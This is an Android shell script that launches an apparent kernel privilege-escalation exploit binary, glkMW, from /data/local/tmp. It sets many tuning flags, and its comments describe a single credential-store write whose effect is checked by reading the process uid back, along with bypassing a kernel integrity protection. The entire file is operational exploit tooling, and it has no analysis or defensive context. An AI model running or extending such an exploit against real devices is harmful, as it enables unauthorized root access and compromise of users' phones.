#!/system/bin/sh
# Round 108: the leanest landing probe.
#   unshare -> ONE cred store -> read /proc/<pid>/status -> park.
# No kread, no target check, no retries: every extra chain multiplies the chance
# of dying, and the uid readback alone tells us whether the store executed.
export GLK_L5=1
export GLK_HKIP_UNSHARE=1
export GLK_PARK_AFTER_STORE=1
export GLK_SIGKICK=1
export GLK_SHIFT=${SHIFT:-4}
export GLK_CLEAN=1
export GLK_OWNER_ZERO=1
export GLK_RELEASE_PIPE=1
export GLK_FAKE_TOP=1
export GLK_ONE_CALL=1
export GLK_NO_FALLBACK=1
export GLK_TASK_OWNER=1
export GLK_ONE_SHOT=1
export GLK_ARM_CHILD=1
export GLK_LOCK_ZEROSLOT=1
export GLK_TIF_FIX=1
export GLK_SLOT_FILE=/data/local/tmp/gl.slot
cd /data/local/tmp
timeout 300 ./glkMW --load-prebuilt-profile ./profile.bin > /data/local/tmp/l5_r124.log 2>&1
echo "rc=$?" > /data/local/tmp/l5_r124.rc
sync
